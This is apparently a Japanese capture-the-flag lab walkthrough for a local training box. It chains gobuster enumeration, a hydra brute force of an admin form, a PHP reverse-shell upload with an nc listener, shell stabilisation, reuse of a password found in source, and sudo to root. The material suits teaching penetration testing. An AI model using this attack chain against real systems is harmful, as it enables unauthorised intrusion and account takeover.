# 01. box1 — gobuster → hydra → upload → rev shell → SSH で制圧 → root.txt

> 攻撃箱→対象は **`box1-web.local`（80/22）** で到達（短い `box1-web` も可）。ブラウザは**ホストの `http://localhost:8080`**。

## 0. 準備（攻撃箱の中・kali@attacker）
```bash
make up
make attack
# 必要な辞書だけ取得
mkdir -p ~/wl
curl -fsSL -o ~/wl/common.txt \
  https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt
curl -fsSL -o ~/wl/rockyou-75.txt \
  https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Leaked-Databases/rockyou-75.txt
```

## 1. ディレクトリ列挙（gobuster）
```bash
gobuster dir -u http://box1-web.local/ -w ~/wl/common.txt
```
→ トップは普通の企業サイトだが、裏に複数のパスが隠れている。`/blog` `/news` `/careers` は
中身のないダミー（デコイ）で行き止まり。**管理画面の入口は `/backoffice`**。
`/admin` を手で叩いても出ないので、列挙結果を 1 つずつ見て当たりを選ぶ。

## 2. ブルートフォース（hydra）
```bash
hydra -l admin -P ~/wl/rockyou-75.txt box1-web.local \
  http-post-form "/backoffice/:username=^USER^&password=^PASS^:Invalid credentials"
```
→ `admin:felicidad`（約2000番目。当たるまで少し時間がかかる＝攻撃してる感）。

## 3. ログイン → アップロード機能
ブラウザ `http://localhost:8080/backoffice/` でログイン → 同じ `/backoffice/` が資料アップロード画面になる。
（**保存先ディレクトリは画面に表示されない**ことに注意。）

## 4. 保存先を特定（gobuster 再実行・ここが肝）
アップロードしても保存先 URL は教えてくれない。`/backoffice/` 配下をもう一度列挙して突き止める。
```bash
gobuster dir -u http://box1-web.local/backoffice/ -w ~/wl/common.txt
```
→ `/backoffice/uploads/`（`Options +Indexes` で一覧露出・未認証で閲覧可）を発見。

## 5. リバースシェルの設置
```bash
# 攻撃箱で待ち受け（tmux の別ペイン推奨）
nc -lvnp 4444
```
`/backoffice/` のフォームから `~/exploits/box1/php-reverse-shell.php` をアップロード。

## 6. 発火 → www-data シェル
ブラウザで `http://localhost:8080/backoffice/uploads/php-reverse-shell.php` にアクセス → 攻撃箱に www-data シェル。

## 7. シェルの安定化（dumb shell → PTY）
box1 には `python3` が入っているのでお約束が使える。
```bash
# ── ターゲット側（返ってきた dumb shell 内で）
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z で一旦ローカル（攻撃箱）へ戻す
# ── 攻撃箱側
stty raw -echo; fg
# （Enter を一度押す）ターゲットに戻ったら端末を整える
export TERM=xterm
stty rows 50 cols 200     # 攻撃箱の `stty -a` で見た実サイズに合わせる
```
> 抜けて端末が乱れたら、攻撃箱側で（表示されなくても）`reset` と打って Enter。`stty sane` でも可。

## 8. 権限昇格 → SSH で制圧 → フラグ回収
```bash
# ターゲット側（www-data）
ls -la /home                     # → webadmin ユーザーがいる
cat /var/www/html/inc/auth.php   # → 旧パスワードのコメント（“使い回しなので削除”）が残っている
```
その“使い回し”パスワードで SSH ログイン（webadmin は全 sudo・NOPASSWD）:
```bash
# 攻撃箱側
ssh webadmin@box1-web.local      # パスワードは auth.php のコメント値
sudo -i                          # → root。制圧完了
cat /root/root.txt               # → フラグ（CTF 定番。固定ハッシュ）
```
→ **フラグゲットで侵入完了。**

## 付録A. nc が固まった / 残った場合
リバースシェルを `exit` した後に端末が固まることがある。別ターミナルで攻撃箱に入り、残った `nc` を止める。
```bash
make attack
ps aux | grep -i '[n]c -lvnp'    # もしくは: pgrep -a nc
pkill nc                         # or: kill <PID>
reset                            # 端末表示が乱れていれば整える
```

## 学びどころ
弱資格情報 / 無制限アップロード / アップロード先での PHP 実行＋一覧露出 で RCE（www-data）、
**ソース中のパスワード使い回し**で SSH 権限昇格 → root。最後の `root.txt` は CTF の“お作法”紹介。
